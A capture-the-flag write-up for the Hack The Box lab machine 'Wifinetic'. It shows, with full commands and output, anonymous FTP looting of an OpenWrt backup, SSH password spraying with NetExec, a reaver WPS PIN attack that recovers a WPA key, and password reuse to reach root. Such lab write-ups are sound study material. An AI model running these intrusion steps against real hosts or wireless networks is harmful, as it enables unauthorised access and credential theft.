# HackTheBox – Wifinetic Writeup
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Wifinetic  
**Difficulty:** Easy  
**Operating System:** Linux  
**Target IP:** `10.10.11.247`  
**Attack Path:** Anonymous FTP → Credential Discovery → SSH Access → WPS PIN Recovery → Root Access

## Introduction

Wifinetic is an Easy-rated Linux machine on Hack The Box that focuses on wireless networking and WPS authentication weaknesses.

The enumeration begins with an anonymous FTP service that exposes an OpenWrt backup archive. By examining the backup, I discovered wireless network credentials that were also reused for the `netadmin` SSH account.

After obtaining an initial shell, I enumerated the system and discovered multiple wireless interfaces and the `reaver` binary with the `cap_net_raw` capability. Reaver is a WPS auditing tool that can recover wireless credentials by exploiting weaknesses in WPS PIN authentication.

Using the discovered wireless interfaces, I recovered the WPA password, which was also reused as the root password. This ultimately provided complete access to the machine.

## 1. Reconnaissance

I started with a full TCP port scan to identify the available services.

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ nmap -p- --min-rate 10000 10.10.11.247
```

**Results:**

```text
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
53/tcp open  domain
```

Three open TCP ports were identified:

- Port 21 – FTP
- Port 22 – SSH
- Port 53 – DNS

Next, I performed service and version detection.

```bash
iamwhoiam@stp369:~$ nmap -sC -sV -p 21,22,53 10.10.11.247
```

```text
PORT   STATE SERVICE    VERSION
21/tcp open  ftp        vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed
| -rw-r--r-- 1 ftp ftp 4434 MigrateOpenWrt.txt
| -rw-r--r-- 1 ftp ftp 2501210 ProjectGreatMigration.pdf
| -rw-r--r-- 1 ftp ftp 60857 ProjectOpenWRT.pdf
| -rw-r--r-- 1 ftp ftp 40960 backup-OpenWrt-2023-07-26.tar
| -rw-r--r-- 1 ftp ftp 52946 employees_wellness.pdf

22/tcp open  ssh        OpenSSH 8.2p1 Ubuntu
53/tcp open  tcpwrapped
```

The most interesting finding was that anonymous FTP authentication was enabled. I decided to investigate this service first.

## 2. FTP Enumeration

I connected to the FTP server using the anonymous account.

```bash
iamwhoiam@stp369:~$ ftp 10.10.11.247
```

```text
Connected to 10.10.11.247.
220 (vsFTPd 3.0.3)
Name: anonymous
230 Login successful.
```

After logging in, I listed the available files.

```text
ftp> ls
```

```text
MigrateOpenWrt.txt
ProjectGreatMigration.pdf
ProjectOpenWRT.pdf
backup-OpenWrt-2023-07-26.tar
employees_wellness.pdf
```

The OpenWrt backup archive looked particularly interesting because configuration backups can contain sensitive information.

I downloaded all the files using `mget`.

```text
ftp> prompt off
ftp> mget *
```

After downloading the files, I extracted the backup archive.

```bash
iamwhoiam@stp369:~$ mkdir backup
iamwhoiam@stp369:~$ tar -xf backup-OpenWrt-2023-07-26.tar -C backup
```

The archive contained an `etc` directory with several configuration files.

```bash
iamwhoiam@stp369:~$ ls backup/etc
```

```text
config  dropbear  group  hosts  inittab  luci-uploads
nftables.d  opkg  passwd  profile  rc.local  shells
sysctl.conf  uhttpd.crt  uhttpd.key
```

I checked the `passwd` file to identify the available accounts.

```bash
iamwhoiam@stp369:~$ cat backup/etc/passwd
```

One interesting entry was:

```text
netadmin:x:999:999::/home/netadmin:/bin/false
```

Next, I inspected the wireless configuration.

```bash
iamwhoiam@stp369:~$ cat backup/etc/config/wireless
```

The configuration contained the following information:

```text
config wifi-iface 'wifinet0'
        option device 'radio0'
        option mode 'ap'
        option ssid 'OpenWrt'
        option encryption 'psk'
        option key 'VeRyUniUqWiFIPasswrd1!'

config wifi-iface 'wifinet1'
        option device 'radio1'
        option mode 'sta'
        option network 'wwan'
        option ssid 'OpenWrt'
        option encryption 'psk'
        option key 'VeRyUniUqWiFIPasswrd1!'
```

I discovered the wireless network password:

```text
VeRyUniUqWiFIPasswrd1!
```

This could potentially be reused for SSH authentication.

## 3. DNS Enumeration

The downloaded documents also revealed the domain name `wifinetic.htb`.

I added the hostname to `/etc/hosts`.

```bash
iamwhoiam@stp369:~$ echo "10.10.11.247 wifinetic.htb" | sudo tee -a /etc/hosts
```

I also attempted a DNS zone transfer.

```bash
iamwhoiam@stp369:~$ dig axfr @10.10.11.247 wifinetic.htb
```

The attempt did not reveal any useful subdomains, so I continued with the SSH service.

## 4. Initial Access – SSH as netadmin

Since I had discovered a password in the wireless configuration and a list of usernames in the backup, I decided to test for password reuse.

I created a username list.

```bash
iamwhoiam@stp369:~$ awk -F: '{print $1}' backup/etc/passwd > users.txt
```

Then I used NetExec to test the credentials against SSH.

```bash
iamwhoiam@stp369:~$ nxc ssh 10.10.11.247 -u users.txt -p 'VeRyUniUqWiFIPasswrd1!' --continue-on-success
```

Most accounts failed, but the `netadmin` account accepted the password.

```text
SSH  10.10.11.247  22  [-] root:VeRyUniUqWiFIPasswrd1!
SSH  10.10.11.247  22  [-] daemon:VeRyUniUqWiFIPasswrd1!
SSH  10.10.11.247  22  [+] netadmin:VeRyUniUqWiFIPasswrd1!
```

I connected using SSH.

```bash
iamwhoiam@stp369:~$ ssh netadmin@10.10.11.247
```

```text
Welcome to Ubuntu 20.04.6 LTS
netadmin@wifinetic:~$
```

After obtaining the shell, I retrieved the user flag.

```bash
netadmin@wifinetic:~$ cat user.txt
```

## 5. Privilege Escalation Enumeration

I started enumerating the target to identify possible privilege-escalation opportunities.

First, I checked the home directories.

```bash
netadmin@wifinetic:~$ ls -la
netadmin@wifinetic:~$ ls /home
```

Several other user directories were present, but I couldn't access anything particularly useful.

I also inspected `/opt`.

```bash
netadmin@wifinetic:~$ ls -la /opt/share
```

Interestingly, it contained the same files that were available through anonymous FTP.

### Checking SUID and SGID binaries

Next, I searched for SUID and SGID binaries.

```bash
netadmin@wifinetic:~$ find / -perm -4000 -o -perm -2000 2>/dev/null
```

Most of the results were standard Linux binaries, so nothing immediately useful stood out.

### Checking Linux capabilities

I then checked for binaries with special Linux capabilities.

```bash
netadmin@wifinetic:~$ getcap -r / 2>/dev/null
```

**Interesting output:**

```text
/usr/bin/ping = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/reaver = cap_net_raw+ep
```

The `/usr/bin/reaver` entry caught my attention.

Reaver is a tool used for auditing wireless networks by testing weaknesses in Wi-Fi Protected Setup (WPS).

This suggested that the wireless interfaces on the machine might be important for privilege escalation.

## 6. Wireless Interface Enumeration

I checked the available network interfaces.

```bash
netadmin@wifinetic:~$ ifconfig
```

The machine had six interfaces:

```text
eth0
lo
mon0
wlan0
wlan1
wlan2
```

The most interesting interfaces were:

- `wlan0` – Wireless access point.
- `wlan1` – Wireless client.
- `wlan2` – Additional wireless client.
- `mon0` – Monitor-mode interface.

I also checked the wireless configuration.

```bash
netadmin@wifinetic:~$ cat /etc/wpa_supplicant.conf
```

Access was denied, but the `iw` command provided the information needed.

```bash
netadmin@wifinetic:~$ iw dev
```

**Relevant output:**

```text
phy#2
    Interface mon0
        type monitor

    Interface wlan2
        type managed

phy#1
    Interface wlan1
        ssid OpenWrt
        type managed
        channel 1

phy#0
    Interface wlan0
        ssid OpenWrt
        type AP
        channel 1
```

From this output, I identified:

- Monitor interface: `mon0`
- Access point interface: `wlan0`
- SSID: `OpenWrt`

The MAC address of `wlan0` was:

```text
02:00:00:00:00:00
```

These details would be needed to run Reaver.

## 7. WPS PIN Recovery Using Reaver

Wi-Fi Protected Setup (WPS) is designed to simplify wireless authentication by allowing users to connect using an eight-digit PIN.

However, weaknesses in the original WPS PIN authentication mechanism significantly reduce the number of combinations required to recover the PIN.

Reaver takes advantage of this weakness to recover the WPS PIN and the associated WPA pre-shared key.

I first executed Reaver without arguments to understand its usage.

```bash
netadmin@wifinetic:~$ reaver
```

The tool required two main arguments:

```text
-i, --interface=<wlan>
-b, --bssid=<mac>
```

I already had both values from the wireless interface enumeration.

The monitor interface was `mon0`, and the access point BSSID was `02:00:00:00:00:00`.

I executed:

```bash
netadmin@wifinetic:~$ reaver -i mon0 -b 02:00:00:00:00:00 -vv
```

Reaver successfully communicated with the wireless access point and recovered the credentials.

```text
[+] Waiting for beacon from 02:00:00:00:00:00
[+] Switching mon0 to channel 1
[+] Received beacon from 02:00:00:00:00:00
[+] Associated with 02:00:00:00:00:00 (ESSID: OpenWrt)

[+] Pin cracked in 2 seconds

[+] WPS PIN: '12345670'
[+] WPA PSK: 'WhatIsRealAnDWhAtIsNot51121!'
[+] AP SSID: 'OpenWrt'
```

The recovered wireless password was:

```text
WhatIsRealAnDWhAtIsNot51121!
```

This was the key to the final privilege-escalation step.

## 8. Root Access

Since the recovered WPA password was different from the initial SSH password, I tested whether it was reused by the root account.

From the existing `netadmin` session, I executed:

```bash
netadmin@wifinetic:~$ su -
```

I entered the recovered password when prompted.

```text
Password:
root@wifinetic:~#
```

Authentication succeeded, and I obtained a root shell.

Finally, I retrieved the root flag.

```bash
root@wifinetic:~# cat /root/root.txt
```
![](images/2.png)
## 9. Conclusion

Wifinetic was an interesting machine because its privilege-escalation path involved wireless networking rather than a traditional Linux kernel exploit or misconfigured SUID binary.

The initial foothold came from anonymous FTP access, which exposed an OpenWrt backup containing a wireless password. That password was reused for the `netadmin` SSH account.

After gaining access, I discovered the Reaver binary with the `cap_net_raw` capability and several virtual wireless interfaces. Using the monitor-mode interface and the access point's BSSID, I recovered the WPS PIN and WPA password.

Finally, password reuse allowed me to switch from `netadmin` to root.

**Key takeaway:** Exposed configuration backups, insecure WPS implementations, excessive capabilities, and password reuse can combine to create a complete compromise of a Linux system.

---


